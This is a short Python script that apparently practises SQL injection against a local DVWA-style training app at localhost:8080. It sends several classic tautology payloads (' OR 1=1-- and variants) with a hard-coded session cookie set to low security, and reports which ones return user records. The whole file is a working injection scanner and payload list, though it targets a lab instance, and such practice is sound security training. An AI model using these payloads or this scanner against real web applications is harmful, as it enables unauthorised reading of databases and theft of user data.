import requests

sql_injection = ["' OR 'a'='a'--",
    '" OR 1=1--',
    "' OR 1=1#",
    "' OR 1=1/*",
    "' OR 1=1--+"]
base_url = "http://localhost:8080/vulnerabilities/sqli/"
cookies = {"PHPSESSID":"ukgumiqq7k6u6nn20l88b3l2k1", "security": "low"}

for i in sql_injection:
    responce = requests.get(f"{base_url}?id={i}&Submit=Submit#", cookies=cookies)
    if responce.status_code == 200:
        if "First name" in responce.text or "Surname" in responce.text:
            print(f"[+] SQl injection find using the {i}")
        else:
            print(f"[-] SQl injection not find using the {i}")
            